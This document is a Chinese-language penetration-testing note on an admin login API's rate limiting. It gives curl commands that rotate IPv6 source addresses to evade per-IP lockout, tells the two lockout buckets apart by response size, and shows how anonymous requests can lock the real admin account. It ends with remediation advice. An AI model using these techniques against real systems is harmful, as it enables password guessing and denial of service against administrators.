# 后台登录双桶锁定：IP 桶可按源地址绕过 / 账号桶跨 IP 共享且可被匿名填满

> 适用：自研后台登录 JSON API（如 `POST /api/admin/login`），会话前先取 CSRF（如 `GET /api/auth/csrf`）。
> 关键不是"有没有 429"，而是**把每一个 429 归因到哪个桶**。两个桶的响应体字节数与文案不同，可精确区分。

## 0. 前置条件

- 零账号、零凭据；登录端点无需认证即可到达（需要先取匿名 CSRF + Cookie 的除外）。
- 验证机必须能**自由切换源地址**：本机自带 IPv6 时，`ip -6 addr` 可见 `2a01:xxxx:xxxx:xxxx::/64` 下数百个可用地址，用 `curl -6 --interface <源地址>` 逐发指定。
- 目标域常对平台 mitm 代理 TLS 握手 EOF，必须 `--noproxy '*'` 直连；走代理会同时改写源地址，直接毁掉 IP 维度判据。
- 串行执行，每次换源前先确认该地址从未向目标发过包。

## 1. 建立匿名会话（同一 curl -c/-b）

```bash
H=https://<target>
curl -sS -k -6 --noproxy '*' --interface <源地址A> \
     -c jar_A.txt -b jar_A.txt "$H/api/auth/csrf"
# 期望 200 + {"csrfToken":"..."} + Set-Cookie
```

后续 POST 必须带同一会话的 `X-CSRF-Token` 与 Cookie，否则直接 401/403，根本没进限速中间件。

## 2. 三态基线（判据表，先记住再发包）

| HTTP | 长度 | 响应体 | 归因 |
|---|---|---|---|
| 400 | 71B | `{"error":"账号或密码错误","success":false}` | 进到口令校验分支（账号不存在或口令错） |
| 429 | 113B | `{"error":"登录失败次数过多，请 900s 后重试"}` | **IP 桶**（按源地址） |
| 429 | 131B | `{"error":"该账号登录尝试过于频繁，请稍后再试"}` | **账号桶**（按归一化账号，跨源地址） |

> 只按状态码判会直接把两种 429 混为一谈；必须同时记 `size_download` 与中文全文。

## 3. 判 IP 桶键 = 源地址（可绕过）

```bash
# 同一源地址 A，用不存在的账号连发 3 次
for i in 1 2 3; do
  curl -sS -k -6 --noproxy '*' --interface <源地址A> \
    -H "X-CSRF-Token: $T" -H 'Content-Type: application/json' \
    -b jar_A.txt -d "{\"email\":\"zz_no_such_<rand>\",\"password\":\"zz_probe_t$i\"}" \
    -w '\n[%{http_code} %{size_download}]\n' "$H/api/admin/login"
done
# 期望：第 1 发 400/71B，第 2~3 发 429/113B（IP 锁约 900s）

# 立刻换一个从未用过的源地址 B，发同一个不存在的账号
curl -sS -k -6 --noproxy '*' --interface <源地址B> \
  -H "X-CSRF-Token: $T2" -H 'Content-Type: application/json' \
  -b jar_B.txt -d '{"email":"zz_no_such_<rand>","password":"zz_probe_t1"}' \
  -w '\n[%{http_code} %{size_download}]\n' "$H/api/admin/login"
# 期望：400/71B ⇒ 新地址的 IP 桶为空，IP 级惩罚可按源地址完全绕过
```

判据：旧源仍 113B、新源首发 71B ⇒ 桶键是**源地址**，不是账号、不是全站全局。

## 4. 判账号桶 = 归一化账号（跨 IP 共享、可被匿名填满）

```bash
# 用另一个全新源地址 C（此前从未向目标发过任何包），首发就打真实管理员标识
curl -sS -k -6 --noproxy '*' --interface <源地址C> \
  -H "X-CSRF-Token: $T3" -H 'Content-Type: application/json' -b jar_C.txt \
  -d '{"email":"admin","password":"zz_probe_a1"}' \
  -w '\n[%{http_code} %{size_download}]\n' "$H/api/admin/login"
# 命中：429 / 131B「该账号登录尝试过于频繁，请稍后再试」（不是 400）

# 必做对照：同一源地址 C 上，换一个不存在的账号
curl ... -d '{"email":"zz_no_such_<rand>","password":"zz_probe_a2"}' ...
# 命中：400 / 71B ⇒ 源地址 C 的 IP 桶为空，131B 只可能来自账号桶
```

同一源地址上"admin 首发 131B / 不存在账号 400/71B"这一对照是**决定性的**：它同时排除了「该源 IP 被整站封」和「全站统一闸门」两种误判。

账号键归一化验证（每发独立源地址 + 独立 csrf/cookie，串行）：

```bash
{"email":"ADMIN","password":"..."}                 → 429/131B（与 admin 共用计数）
{"email":"administrator","password":"..."}         → 400/71B
{"email":"root","password":"..."}                  → 400/71B
{"email":"admin@<domain>","password":"..."}        → 400/71B
```

⇒ 键是**归一化后的精确账号标识**（大小写归一），不是前缀匹配、不是全域闸门，且该计数在服务端跨源地址共享。

## 5. 后果（双向）

1. **防护绕过面**：按 IP 封禁这一层对能换源地址的验证者等于不存在（IPv6 /64 下数百地址，或代理池）。若目标是"账号桶尚未被填满的其它账号"，即可用无限次尝试做口令强度验证。
2. **可用性/DoS 面**：账号桶无需任何认证即可被填满——任意匿名者对一个已知管理员标识发 2~3 次错口令，即可让真实管理员在锁定期内无法登录后台。本轮只观测机制存在，**未做持续压制**，也未取得任何会话或后台数据。

## 6. 常见失败原因

- **走平台/本机代理**：源地址被改写，"换地址绕过"结论必然失真；该域 mitm 代理常见 TLS EOF（表现为全阴性）。
- **复用同一源地址跑多组**：自己的探测把 IP 桶打满，后续全 113B，误判成"账号锁"。
- **不做同源对照**：只看到 admin 返 131B 就断言账号锁，无法排除"该 IP 被全局限流"；必须补一发不存在账号的 400/71B。
- **把 113B 与 131B 当成同一文案**：两段中文全文不同、长度不同，是两条独立代码路径。
- **未带同一会话 csrfToken/Cookie**：401/403，压根没进限速逻辑。
- **账号桶已被历史探测填满**：对 admin 首发即 131B 本身就是阳性证据，但会让后续"口令验证"永远到不了校验分支——先规划好测试顺序，别把唯一目标账号先锁死。
- **大小写/空格变体**：均归一到同一账号键，不能用来换桶。

## 7. 修复建议

- 限速键改复合维度：`真实源地址（CDN 场景取 CF-Connecting-IP 等可信头）+ 归一化账号 + 设备/会话指纹`；
- 账号维度用指数退避而非长时间硬锁，并提供验证码/邮件确认等自助解锁，避免被第三方当 DoS 武器；
- 统一所有限速响应的状态码、文案与长度，避免桶类型可被外部区分；
- 登录端点加人机校验，管理员账号单独策略。